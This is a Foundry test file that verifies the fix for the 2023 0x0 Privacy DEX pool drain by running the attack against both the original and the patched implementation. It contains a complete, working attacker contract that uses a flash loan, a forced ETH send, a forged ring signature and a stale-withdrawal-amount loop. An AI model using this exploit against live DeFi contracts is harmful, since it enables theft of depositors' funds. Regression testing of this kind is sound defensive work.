// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the 0x0 Privacy DEX (OxODex) pool drain (Sep 2023).
//
// The fix (patch/fix.diff) is the one 0x0 shipped in its redeployed pool implementation
// 0x29d2bcf0d70f95ce16697e645e2b76d218d66109 (block 18,123,127): swapOnWithdrawal() forces
// withdrawalData.wType = Swap before calling withdraw(), so the withdrawal always records ITS
// OWN amount in _lastWithdrawal instead of paying out directly, and _lastWithdrawal is reset
// to 0 after the swap. The patched runtime in patch/runtime/<address>.hex is the patched
// source compiled with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode. The pool proxy 0x3d18…7616 delegatecalls into that implementation.
//
// Run: _shared/run_poc.sh 2023-09-0x0DEX_exp --match-path test/0x0DEX_patch.sol -vv

library Types {
    enum WithdrawalType {
        Direct,
        Swap
    }
}

struct WithdrawalData {
    uint256 amount;
    uint256 ringIndex;
    uint256 c0;
    uint256[2] keyImage;
    uint256[] s;
    Types.WithdrawalType wType;
}

interface IOxODexPool {
    function deposit(uint256 _amount, uint256[4] memory _publicKey) external payable;
    function withdraw(address payable recipient, WithdrawalData memory withdrawalData, uint256 relayerGasCharge)
        external;
    function swapOnWithdrawal(
        address tokenOut,
        address payable recipient,
        uint256 relayerGasCharge,
        uint256 amountOut,
        uint256 deadline,
        WithdrawalData memory withdrawalData
    ) external;
    function getCurrentRingIndex(uint256 amountToken) external view returns (uint256);
    function getRingHash(uint256 _amountToken, uint256 _ringIndex) external view returns (bytes32);
}

interface IWETH9 {
    function deposit() external payable;
    function withdraw(uint256 wad) external;
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IERC20Min {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IUniRouterV2 {
    function swapExactTokensForETH(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface IBalancerVaultMin {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

IOxODexPool constant POOL = IOxODexPool(0x3d18AD735f949fEbD59BBfcB5864ee0157607616); // proxy
IWETH9 constant WETH = IWETH9(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Min constant USDC = IERC20Min(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IBalancerVaultMin constant BALANCER = IBalancerVaultMin(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
IUniRouterV2 constant ROUTER = IUniRouterV2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

/// The attack from test/0x0DEX_exp.sol (the verified attacker contract's logic), without the
/// Foundry cheatcodes, moved into its own contract so it can run against both versions. It is
/// the same code as the Playground's exploit contract.
contract OxODexAttacker {
    uint256 private constant Bx =
        1_368_015_179_489_954_701_390_400_359_078_579_693_043_519_447_331_113_978_918_064_868_415_326_638_035;
    uint256 private constant By =
        9_918_110_051_302_171_585_080_402_603_319_702_774_565_515_993_150_576_347_155_970_296_011_118_125_764;
    uint256 private constant Hx =
        2_286_484_483_920_925_456_308_759_965_850_684_826_720_807_236_777_393_886_284_879_343_816_677_643_124;
    uint256 private constant Hy =
        1_804_024_400_776_434_902_361_310_543_986_557_260_474_938_171_670_710_692_674_407_862_657_333_646_188;
    uint256 private constant curveN = 0x30644e72e131a029b85045b68181585d2833e84879b9709143e1f593f0000001;

    function attack() external {
        address[] memory tokens = new address[](1);
        tokens[0] = address(WETH);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 11 ether;
        BALANCER.flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory fees, bytes memory)
        external
        payable
    {
        WETH.withdraw(amounts[0]);
        exploit();

        USDC.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(USDC);
        path[1] = address(WETH);
        ROUTER.swapExactTokensForETH(USDC.balanceOf(address(this)), 0, path, address(this), block.timestamp);
        WETH.deposit{value: amounts[0] + fees[0]}();
        WETH.transfer(address(BALANCER), amounts[0] + fees[0]);
    }

    function exploit() internal {
        uint256 poolETHBalance = address(POOL).balance;
        poolETHBalance = 10 ether - (poolETHBalance - (poolETHBalance / 10 ether) * 10 ether);
        new ForceSend{value: poolETHBalance}();

        WithdrawalData memory w;
        uint256 ringIndex = deposit(10 ether);
        w = withdrawData(address(this), 10 ether, ringIndex);
        w.wType = Types.WithdrawalType.Swap;
        POOL.swapOnWithdrawal(address(USDC), payable(address(this)), 0, 0, block.timestamp, w);

        while (address(POOL).balance >= 10 ether) {
            ringIndex = deposit(0.1 ether);
            w = withdrawData(address(this), 0.1 ether, ringIndex);
            // wType left as Direct (0)
            POOL.swapOnWithdrawal(address(USDC), payable(address(this)), 0, 0, block.timestamp, w);
        }
    }

    function deposit(uint256 amount) internal returns (uint256 ringIndex) {
        uint256[4] memory pks = [0x1, 0x2, Bx, By];
        ringIndex = POOL.getCurrentRingIndex(amount);
        POOL.deposit{value: amount + (amount * 9) / 1000}(amount, pks);
    }

    function withdrawData(address recv, uint256 amount, uint256 ringIndex)
        public
        view
        returns (WithdrawalData memory w)
    {
        bytes32 ringHash = POOL.getRingHash(amount, ringIndex);
        (uint256[2] memory c, uint256[2] memory s) = generateSignature(ringHash, recv);
        w.amount = amount;
        w.ringIndex = ringIndex;
        w.c0 = c[0];
        w.keyImage = [Hx, Hy];
        w.s = new uint256[](2);
        w.s[0] = s[0];
        w.s[1] = s[1];
    }

    // A valid LSAG signature by the holder of private key 1 (public key G = (1, 2)) over
    // (ringHash, recv) for the ring {G, B}.
    function generateSignature(bytes32 ringHash, address recv)
        public
        view
        returns (uint256[2] memory c, uint256[2] memory s)
    {
        uint256[2] memory G = [uint256(0x1), uint256(0x2)];
        uint256[2] memory H = [Hx, Hy];
        uint256[2] memory B = [Bx, By];
        c[1] = createHash(ringHash, recv, G, H);
        s[1] = 1;
        c[0] = createHash(ringHash, recv, ecAdd(G, ecMul(B, c[1])), ecMul(H, c[1] + 1));
        s[0] = curveN + 1 - c[0];
    }

    function ecAdd(uint256[2] memory p, uint256[2] memory q) internal view returns (uint256[2] memory r) {
        assembly {
            let fp := mload(0x40)
            mstore(fp, mload(p))
            mstore(add(fp, 0x20), mload(add(p, 0x20)))
            mstore(add(fp, 0x40), mload(q))
            mstore(add(fp, 0x60), mload(add(q, 0x20)))
            pop(staticcall(gas(), 0x06, fp, 0x80, r, 0x40))
        }
    }

    function ecMul(uint256[2] memory p, uint256 k) internal view returns (uint256[2] memory kP) {
        assembly {
            let fp := mload(0x40)
            mstore(fp, mload(p))
            mstore(add(fp, 0x20), mload(add(p, 0x20)))
            mstore(add(fp, 0x40), k)
            pop(staticcall(gas(), 0x07, fp, 0x60, kP, 0x40))
        }
    }

    function createHash(bytes32 ringHash, address recv, uint256[2] memory p1, uint256[2] memory p2)
        internal
        pure
        returns (uint256 hash)
    {
        assembly {
            let fp := mload(0x40)
            mstore(fp, 0x1)
            mstore(add(fp, 0x20), 0x2)
            mstore(add(fp, 0x40), Bx)
            mstore(add(fp, 0x60), By)
            mstore(add(fp, 0x80), Hx)
            mstore(add(fp, 0xa0), Hy)
            mstore(add(fp, 0xd4), recv)
            mstore(add(fp, 0xc0), ringHash)
            mstore(add(fp, 0xf4), mload(p1))
            mstore(add(fp, 0x114), mload(add(p1, 0x20)))
            mstore(add(fp, 0x134), mload(p2))
            mstore(add(fp, 0x154), mload(add(p2, 0x20)))
            hash := mod(keccak256(fp, 0x174), curveN)
        }
    }

    receive() external payable {}
}

contract ForceSend {
    constructor() payable {
        selfdestruct(payable(address(POOL)));
    }
}

contract OxODexPatchTest is Test {
    address constant IMPL = 0x6128d5F7c64Dab48a1C66f9D62EaeFa1d5aA03ed; // OxODexPool implementation
    string constant PATCHED_RUNTIME = "patch/runtime/0x6128d5f7c64dab48a1c66f9d62eaefa1d5aa03ed.hex";
    bytes32 constant LAST_WITHDRAWAL_SLOT = bytes32(uint256(3)); // OxODexPool._lastWithdrawal

    uint256 constant Bx =
        1_368_015_179_489_954_701_390_400_359_078_579_693_043_519_447_331_113_978_918_064_868_415_326_638_035;
    uint256 constant By =
        9_918_110_051_302_171_585_080_402_603_319_702_774_565_515_993_150_576_347_155_970_296_011_118_125_764;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_115_707);
        vm.label(address(POOL), "OxODexPool (proxy)");
        vm.label(IMPL, "OxODexPool (implementation)");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original implementation the attack drains the pool.
    function test_vulnerable_poolDrained() public {
        uint256 poolBefore = address(POOL).balance;
        OxODexAttacker attacker = _newAttacker();
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: pool ETH before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool ETH after", address(POOL).balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker ETH profit", address(attacker).balance, 18);
        assertGt(address(attacker).balance, 39 ether, "vulnerable pool should pay out ~39.45 ETH");
        assertLt(address(POOL).balance, 10 ether, "pool should be drained below 10 ETH");
    }

    /// Patched: the same attack reverts as a whole; the pool keeps all its ETH.
    /// Every cheap swap withdrawal now swaps only its own 0.1 ETH (paid in by the attacker).
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = address(POOL).balance;
        OxODexAttacker attacker = _newAttacker();
        // The pool's ETH never goes down, so the loop runs until the attacker cannot pay the
        // next 0.1009 ETH deposit; that failed call (OutOfFunds) reverts with empty data.
        vm.expectRevert(bytes(""));
        attacker.attack();
        emit log_named_decimal_uint("patched: pool ETH before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool ETH after", address(POOL).balance, 18);
        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        assertEq(address(POOL).balance, poolBefore, "pool must keep its ETH");
        assertEq(address(attacker).balance, 0, "attacker must not profit");
    }

    /// Patched, step by step: a 10 ETH swap withdrawal followed by a 0.1 ETH swap withdrawal
    /// sent with wType = Direct. The second swap only spends its own 0.1 ETH.
    function test_patched_staleAmountNotReused() public {
        _applyPatch();
        OxODexAttacker signer = _newAttacker();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");

        _deposit(alice, 10 ether);
        WithdrawalData memory w = signer.withdrawData(alice, 10 ether, POOL.getCurrentRingIndex(10 ether) - 1);
        w.wType = Types.WithdrawalType.Swap;
        POOL.swapOnWithdrawal(address(USDC), payable(alice), 0, 0, block.timestamp, w);
        assertEq(uint256(vm.load(address(POOL), LAST_WITHDRAWAL_SLOT)), 0, "slot cleared after the swap");

        uint256 poolBefore = address(POOL).balance;
        _deposit(bob, 0.1 ether);
        w = signer.withdrawData(bob, 0.1 ether, POOL.getCurrentRingIndex(0.1 ether) - 1);
        w.wType = Types.WithdrawalType.Direct; // the attacker's trick
        uint256 bobEthBefore = bob.balance;
        POOL.swapOnWithdrawal(address(USDC), payable(bob), 0, 0, block.timestamp, w);

        uint256 bobUsdc = USDC.balanceOf(bob);
        emit log_named_decimal_uint("patched: alice USDC for 10 ETH", USDC.balanceOf(alice), 6);
        emit log_named_decimal_uint("patched: bob USDC for 0.1 ETH", bobUsdc, 6);
        assertEq(bob.balance, bobEthBefore, "no direct ETH payout on a swap withdrawal");
        assertEq(address(POOL).balance, poolBefore, "pool pays out exactly the 0.1 ETH bob deposited");
        assertLt(bobUsdc * 50, USDC.balanceOf(alice), "bob gets ~1/100 of alice's USDC, not the same");
        assertGt(bobUsdc, 0, "bob still gets his swap");
    }

    /// Patched: a plain deposit + direct withdraw() still pays the depositor's ETH back.
    function test_patched_directWithdrawStillWorks() public {
        _applyPatch();
        OxODexAttacker signer = _newAttacker();
        address alice = makeAddr("alice");
        _deposit(alice, 1 ether);
        WithdrawalData memory w = signer.withdrawData(alice, 1 ether, POOL.getCurrentRingIndex(1 ether) - 1);
        uint256 poolBefore = address(POOL).balance;
        uint256 aliceBefore = alice.balance;
        POOL.withdraw(payable(alice), w, 0);
        assertEq(alice.balance, aliceBefore + 1 ether, "alice gets her 1 ETH back");
        assertEq(address(POOL).balance, poolBefore - 1 ether, "pool pays exactly 1 ETH");
        vm.expectRevert("ALL_FUNDS_WITHDRAWN");
        POOL.withdraw(payable(alice), w, 0);
    }

    /// The fork state already has code at this test contract's first CREATE address (the
    /// original PoC's deployments), so the attacker is deployed with CREATE2 and a fixed salt.
    function _newAttacker() internal returns (OxODexAttacker) {
        return new OxODexAttacker{salt: keccak256("0x0DEX patch test")}();
    }

    function _deposit(address who, uint256 amount) internal {
        uint256 value = amount + (amount * 9) / 1000; // 0.9% deposit fee
        vm.deal(who, value);
        vm.prank(who);
        POOL.deposit{value: value}(amount, [uint256(0x1), uint256(0x2), Bx, By]);
    }
}
